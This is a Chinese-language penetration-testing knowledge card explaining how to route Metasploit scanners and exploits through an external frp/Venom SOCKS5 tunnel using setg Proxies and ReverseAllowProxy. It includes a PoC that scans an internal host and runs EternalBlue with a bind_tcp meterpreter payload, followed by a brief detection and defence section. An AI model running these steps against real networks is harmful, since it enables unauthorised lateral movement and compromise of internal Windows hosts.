---
id: tools-metasploit-global-proxies-socks-reverseallowproxy-external-pivot
title: Metasploit 走外部 SOCKS5：setg Proxies + ReverseAllowProxy true 让模块与负载经 frp/Venom 隧道
type: scenario
domain: tools
path: tools/metasploit
technique: msf-global-proxies-reverseallowproxy-external-socks
aliases:
- setg Proxies
- ReverseAllowProxy
- MSF 外部 SOCKS 代理
- frp socks 给 MSF 用
- Venom socks MSF
- MSF 无会话打内网
tags:
- metasploit
- msf
- socks
- proxy
- pivot
- frp
- venom
- bind-tcp
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V853
  verified_at: '2026-11-16T09:59:54+08:00'
  notes: 已对照原文与 25 张图核对：图15 确切显示 setg Proxies socks5:192.168.0.175:7777 与 setg ReverseAllowProxy true；图14 frps plugin_socks 监听 7777；图16/17 smb_version 与 smb_ms17_010 scanner 经该代理扫 10.0.1.7；图18 EternalBlue 使用 windows/x64/meterpreter/bind_tcp + RHOST 10.0.1.7；与 autoroute 卡（会话路由）为互补关系非重复；无版本标记
---

## 一句话结论

当已用 frp/Venom 等把内网 SOCKS5 开在攻击机本地端口时，可在 msfconsole 里 `setg Proxies socks5:<host>:<port>` 并 `setg ReverseAllowProxy true`，让 scanner/exploit 模块的出站流量与反向载荷都经该 SOCKS 转发；这样不需要在跳板机上先拿 meterpreter 会话或配 autoroute，直接用 smb_version、ms17_010 等模块打代理出口可达的内网主机，目标不出网时选 `bind_tcp` 由 MSF 主动连入。

## 原理

- **Proxies 是全局数据存储选项**：Metasploit 的 Rex socket 层在建立 TCP 连接时会读取 `Proxies` 配置，按 `socks5:host:port` 把模块发起的连接交给 SOCKS 代理；`setg` 设置的是全局值，之后运行的所有 module 都会继承。
- **与 autoroute 的区别**：autoroute 要求先有一个 meterpreter 会话作为路由网关（路由挂在 session 上）；`Proxies` 走的是外部 SOCKS，无需任何 MSF 会话，适合「跳板机只给了 SOCKS 端口」或「不想上线 C2、只用系统工具 + 代理」的场景。非 MSF 工具则用 proxychains 配同一个 SOCKS。
- **ReverseAllowProxy**：默认情况下 MSF 不允许反向连接（handler 接收、载荷回连）经代理转发，设置 `true` 后才放行反向流量走代理；本文对目标使用 `bind_tcp` 正向载荷，由 MSF 通过 SOCKS 主动连入目标端口，规避内网主机不能回连攻击机的问题。
- **模块侧表现**：smb_version、smb_ms17_010 等 scanner 模块可直接对代理出口可达的 10.0.1.7 扫描；EternalBlue 模块把 payload 换成 `windows/x64/meterpreter/bind_tcp`、RHOST 指向内网目标，run 后 MSF 经 SOCKS 连接目标 445，再由 bind handler 接收会话。
- **前提与边界**：SOCKS 只承载 TCP，ICMP/主机发现类模块仍不可用；代理出口必须能访问目标网段；反向载荷若必须回连攻击机，需要目标所在网络能出站到攻击机，否则用 bind_tcp。

## 触发条件

- 已通过 frp（plugin_socks）、Venom、chisel 等获得一个攻击机本地可达的 SOCKS5 入口，且出口能访问目标内网。
- 攻击机可运行 msfconsole，目标 IP 为代理出口可达的内网地址。
- 目标不能主动回连攻击机（不出网/单向访问）时使用 bind_tcp；能回连且允许反向流量走代理时可使用 reverse 载荷。

## 利用步骤

1. 在跳板机上把 SOCKS 开到攻击机端口（如 frp plugin_socks 本地 7777、Venom `socks 6666`），确认 `curl --socks5` 能访问目标网段。
2. msfconsole 中设置全局代理：`setg Proxies socks5:127.0.0.1:7777`。
3. 允许反向连接走代理：`setg ReverseAllowProxy true`。
4. 用 scanner 模块验证代理连通：`use auxiliary/scanner/smb/smb_version`、`set rhosts <内网IP>`、`run`，确认目标 OS/域信息。
5. 漏洞利用时选择正向载荷避开回连限制：`use exploit/windows/smb/ms17_010_eternalblue`、`set payload windows/x64/meterpreter/bind_tcp`、`set rhosts <内网IP>`、`set lport <bind端口>`、`run`。
6. 拿到会话后如需多网段继续，再考虑 `autoroute` 或新增 SOCKS 端口叠加。

## PoC

```text
msf6 > setg Proxies socks5:192.168.0.175:7777
Proxies => socks5:192.168.0.175:7777
msf6 > setg ReverseAllowProxy true
ReverseAllowProxy => true

msf6 > use auxiliary/scanner/smb/smb_version
msf6 auxiliary(scanner/smb/smb_version) > set rhosts 10.0.1.7
msf6 auxiliary(scanner/smb/smb_version) > run
[+] 10.0.1.7:445 - Host is running Windows 7 Ultimate SP1 (build:7601) (name:WIN7) (domain:REDTEAM)

msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/meterpreter/bind_tcp
msf6 exploit(windows/smb/ms17_010_eternalblue) > set rhosts 10.0.1.7
msf6 exploit(windows/smb/ms17_010_eternalblue) > set lport 4444
msf6 exploit(windows/smb/ms17_010_eternalblue) > run
```

## 变体与关联

- 会话级路由漫游见 [[pentest-lateral-movement-msf-autoroute-multi-session-socks-chain]]；本卡是不依赖 MSF 会话、直接用外部 SOCKS 的轻量替代。
- frp 反向 SOCKS 与端口选择见 [[pentest-lateral-movement-frp-reverse-socks-middle-host-both-roles]]、[[pentest-lateral-movement-frp-egress-allowed-port-selection]]。
- Venom admin/agent SOCKS + proxychains 内网扫描见 [[pentest-lateral-movement-venom-socks-proxychains-internal-scan]]；本卡是把同一 SOCKS 喂给 MSF 模块。
- 不出网目标的正向 meterpreter 细节见 [[pentest-lateral-movement-msf-bind-tcp-meterpreter-egress-blocked]]。
- 变体：把 Proxies 指向 chisel、ssh -D、CS socks 等其他 SOCKS5 入口；对非 MSF 工具用 proxychains 配同一端口。

## 检测与防御

- 内网检测：SOCKS5 握手与长连接、frp/Venom/chisel 特征流量；内网主机 445/135 等端口出现来自代理出口的异常扫描与利用流量。
- 防御：限制内网东西向访问与出站代理；对 frp/Venom 等隧道工具的默认端口和证书指纹告警；分段隔离，使单点 SOCKS 出口无法直达高价值网段。
- MSF 侧：`Proxies` 与 `ReverseAllowProxy` 会在会话配置中留存，事件响应时可作为攻击者使用外部代理的取证线索。
